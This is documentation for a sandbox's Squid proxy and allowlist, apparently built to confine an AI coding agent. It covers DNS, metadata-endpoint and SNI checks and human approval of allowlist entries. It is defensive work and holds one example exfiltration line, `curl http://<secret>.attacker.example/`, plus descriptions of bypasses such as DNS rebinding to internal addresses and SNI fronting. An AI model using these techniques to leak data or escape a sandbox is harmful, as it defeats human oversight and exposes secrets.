# Proxy and allowlist

Programs in the sandbox reach the network only through the Squid proxy, and there only what is on an allowlist.
How to allow hosts is described under [Allowing hosts](../guides/allowlist.md).

## What the proxy lets through

In the shell tool, `curl`, `pip` and the like end up at the proxy.
What is not on the list is denied with 403, and `ocbox blocked` shows what was missing.

Ports: an entry without a port (`repo.example.internal`) applies only to 80 and 443 (`Safe_ports` in `proxy/squid.conf`).
Any other port must be in the allowlist explicitly: an entry with a port (`repo.example.internal:8443`, with `ocbox allow` or in `proxy/allowlist.d/`) allows the host only on exactly this port.
That is why `ocbox blocked` shows host and port.

The allowlist compares names without a DNS query (`dstdomain -n`): a URL with an IP address (`https://203.0.113.5/`) matches only an IP entry.
Without `-n`, Squid looks up the reverse DNS entry of the address and compares that with the list, and whoever controls the reverse DNS of an address could call it `pypi.org`.
Conversely, the proxy resolves only names that it also lets through: the rules for IP entries (`dst`) apply only to URLs that contain an IP address (ACL `ip_literal`).
Otherwise Squid would need the address of every denied name, and a mere `curl http://<secret>.attacker.example/` would have sent the secret to the attacker's DNS server, despite the 403.

Programs that ignore the proxy do not get out at all, because the network of the session has no route to the outside and no external DNS resolution.

Java ignores `HTTPS_PROXY`.
The proxy and the CA are therefore built directly into `net.properties`, the Maven `settings.xml` and the JDK truststore.

## Where the proxy never connects

A name on the list says nothing about where it points.
Whoever controls the DNS of an allowed name could make it point to the dev server of another session (the proxy is attached to every session network), to a service of the computer (it is the gateway of `ocbox-egress`) or to the metadata endpoint of a cloud VM.
The proxy therefore never connects to loopback addresses, link-local addresses and addresses from the networks it is attached to itself, not even if such an address is on the list itself (ACL `blocked_dst`).
`reload-allowlist` rewrites the networks (IPv4 and IPv6) from the container's routes at every load, and `ocbox` attaches the proxy to the network of a session before it has it load.
The metadata endpoints that clouds offer over IPv6 are not link-local, so the ones of AWS, Google Cloud and Oracle Cloud are in the list as addresses.
If a name has several addresses, one of them is enough for the denial.

- **When it checks:** Where Squid would resolve the name anyway, so never for a name that is not on the list.
    For HTTP in the rule that lets the name through (answer 403).
    For `CONNECT` only in the `splice` rule, after the name in the TLS handshake has matched, too (the connection ends in the handshake).
    This keeps the check of `ocbox doctor` free of DNS: it asks for an allowed name that does not exist.
- **The address checked is the one used:** Squid keeps a DNS answer in the cache for at least one minute (`negative_dns_ttl`), even if the answer itself names a lifetime of 0.
    The connection therefore goes to the address that was checked, and a DNS server that names another one the second time gains nothing (reproduced, see [What is tested](../development/tested.md)).
- **What remains:** An allowed name still reaches other private addresses (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16` outside the Docker networks).
    That is how internal hosts such as a repository manager are named.
    So a name whose DNS an attacker controls can point to a device in the local network or to the computer's address in this network, on the allowed ports.
    What helps against this is allowing only hosts that you know.

## The computer itself

Containers know the computer that Docker runs on under special names, above all `host.docker.internal`.
With Docker Desktop, the name points to an address in the network of the Docker VM, and what connects there arrives at `localhost` of the computer, even at services that listen only there.
For the proxy, this is a second loopback.
So only [`ocbox forward`](ports.md) leads to `localhost` of the computer, per project and per port, and never the allowlist:

- The proxy denies the names under `.docker.internal`, `.containers.internal`, `.lima.internal` and `.rancher-desktop.internal`, whatever is on the lists (ACL `this_computer`), without resolving them.
    `ocbox allow` does not accept them and names `ocbox forward`.
- The addresses behind these names are in `blocked_dst`, for another allowed name that points there.
    `reload-allowlist` asks for them once per start of the proxy container.
    Docker answers its own names itself.
    If it does not know them (Docker directly on the computer, without a VM), the question goes to the DNS server, the answer is "does not exist", and nothing is added.

A service of the computer that listens in the network (on `0.0.0.0` or the address in the LAN) is, for the proxy, a host of the local network like any other and can be allowed by this address.

## Name in the TLS handshake

The host in the `CONNECT` is only what the client tells the proxy.
In the tunnel, it could ask the server for another name in the TLS handshake (SNI), and a server that serves many names under one address (a CDN) then answers as this other one.
For every `CONNECT`, the proxy therefore reads the name from the handshake (`ssl_bump peek`) and passes the connection through unchanged (`splice`) only if this name is allowed for the session on this port, too.
Otherwise it ends the connection before the server sees anything of it.
Nothing is decrypted: the proxy issues no certificates, no additional CA is needed in the sandbox, and the client still checks the real certificate of the server.
In detail:

- A handshake without a name is ended.
    Otherwise the server could choose the website by the `Host` header of the encrypted request.
    Today's clients always give a name, only very old ones are affected.
    A small helper program (`proxy/tls-name.sh`) tells Squid whether there is a name: the ACL for the name itself silently takes the host of the `CONNECT` if there is none.
- With a `CONNECT` to an allowed IP address, every name gets through, and also a handshake without a name: the entry names the address, and clients give no name for an address.
- The name must be on the list, but it need not be the same as in the `CONNECT`.
- A tunnel that does not begin with a TLS handshake is ended.
    So only TLS runs over `CONNECT`, no SSH and no plain HTTP (that goes through the proxy without `CONNECT`).
- In these cases, the client sees a broken-off TLS handshake, not a 403: the proxy has already agreed to the `CONNECT` before it knows the name.
    `ocbox blocked` shows the denied name like a denied host.
    An allowed host that cannot be reached looks the same.
- To read the handshake, Squid needs a certificate on the port, and without one it would pass every tunnel through unchecked.
    The proxy container creates its own at the start, and it never goes to a client.
- `ocbox doctor` shows in the line `TLS name check of the proxy:` whether the check works on the running proxy.
    A proxy without it (a Squid without OpenSSL, a missing certificate) answers all other checks correctly.
    For the duration of the check, `ocbox doctor` therefore gives its own session an allowlist entry with a name that does not exist (`allowed-<pid>.ocbox-doctor.invalid`) and asks from the sandbox for a tunnel there with another name in the handshake.
    A proxy that checks ends the connection without looking for the host and writes this to the log (`terminate` and the name).
    `ocbox doctor` reads this line.
    If the check is missing, it ends with an error.

## Allowlist per project

Besides the global allowlist (proxy image plus `~/.config/opencode-sandbox/allowlist.d/*.txt`), every project has its own list: `allowlist.d/projects/<project>-<hash>.txt` in the config folder, the same key as for the home.
It applies only to sessions of this project.

- **Assignment:** The proxy is attached to every session network, and every network has its own subnet.
    At the start, `ocbox` writes the line `<subnet> <project> <addresses>` to `~/.local/share/opencode-sandbox/run/sessions/<container>.txt` (read-only in the proxy under `/etc/squid/sessions`).
    From this, `reload-allowlist` makes a `src` ACL per session that allows only together with the hosts of the project.
    At the end of the session, `ocbox` removes the file, and the next `ocbox` clears away remains of ended sessions.
    The addresses are those of the proxy, the fetcher and the LLM gateway in this network.
    They are not the sandbox: the proxy denies a request from there, even for hosts on the global allowlist.
    So the lists apply only to the sandbox, not to the containers next to it.
    If `ocbox` finds no address for one of these containers, the session does not start.
    If one of the three restarts while sessions are running, `ocbox` enters the new addresses.
    Squid is reloaded at the start of every session.
    If that fails, the session does not start, and `ocbox` removes its file again: a proxy that has not loaded the file knows neither the project of the session nor the addresses that it must not serve in its network.
- **Entries that open more than one host:** `ocbox` looks at every entry before it gets onto a list (`EntryRisk`).
    - Never accepted is a place where the proxy does not connect anyway: `localhost`, loopback and link-local addresses, the containers of `ocbox` itself (`ocbox-fetch:8000`) and the computer under its names in containers (`host.docker.internal`, see [The computer itself](#the-computer-itself)).
        The entry would look allowed and do nothing.
        For a port of your computer there is `ocbox forward`, and the message names it.
    - Only after an extra question does `ocbox allow` accept what opens more than it seems to: a whole top-level domain (`.com`), a network larger than /16 and a name without a dot (a host in the local network or a container next to the proxy).
        The question names what the entry opens.
        Without a terminal it is not entered.
        The reason: the request for `ocbox allow` often comes from the agent.
    - From a file of the project (`.sandbox/allowlist.txt`, also through the draft), `ocbox` never accepts such entries.
        It names them at the start with the reason.
        Among ten registries, they would be just one line in a yes/no question.
    - What consists only of digits and dots must be an IPv4 address or an IPv4 network.
        Squid shuts itself down on a line such as `10.0.0.0/99`, for all sessions (reproduced with Squid 6.14).
        `reload-allowlist` therefore also leaves such lines out of lists changed by hand and checks the configuration with `squid -k parse` before the running Squid loads it.
        If that fails, Squid keeps what it has, and `ocbox` reports the error.
    - `ocbox` recognizes a top-level domain only by a single label.
        `.co.uk` counts as an ordinary entry.
- **What `ocbox` can say about an entry:** The request for `ocbox allow <host>` often comes from the agent, and whoever runs it can rarely judge the name.
    `ocbox` does not resolve the name and does not rate it.
    It says the one thing it knows: how often in the last 2 hours the proxy has denied what the entry opens (`blocked in the last 2h (14)`), counted for the project and with `-g` for all.
    `not blocked in the last 2h: no session asked for it` means that no session has asked for the name in that time.
    Without a running proxy the line is missing, and also when you choose from the list (`ocbox allow` without a host): only denied hosts are there.
- **Age of an entry:** An allowed host does not expire.
    `ocbox allow` writes the day next to every entry (`# added 2026-12-10`), and `ocbox allowlist` shows it next to your own entries.
    The list in the proxy image and lines written by hand have none.
    `ocbox` does not show when an entry was last used: the proxy's log reaches back only to its last start and is limited to 30 MB.
- **Request from the project:** `.sandbox/allowlist.txt` in the repo never applies directly, because the agent can write to the project folder.
    At the start, `ocbox` shows the hosts from it that are still missing and enters them into the list on the host only after a "y" in the terminal.
    If the same start asks for the approval of a project image, `ocbox` shows both together and asks once (`y` for both, `i` only for the image), so that two questions in a row do not become a habit.
    Every version of the file is asked about once, even after a "no" (remembered in `~/.local/share/opencode-sandbox/project-allowlist/`).
    Without a terminal nothing is entered.
    In the session, `.sandbox/` is mounted read-only.
    The AI suggests hosts in `.sandbox/draft/allowlist.txt`, `ocbox project apply` shows them in the diff, and the one "y" there enters them, too.
    It applies only to the hosts from the draft that the question names.
    What is already in `.sandbox/allowlist.txt` and was declined at the start stays declined.
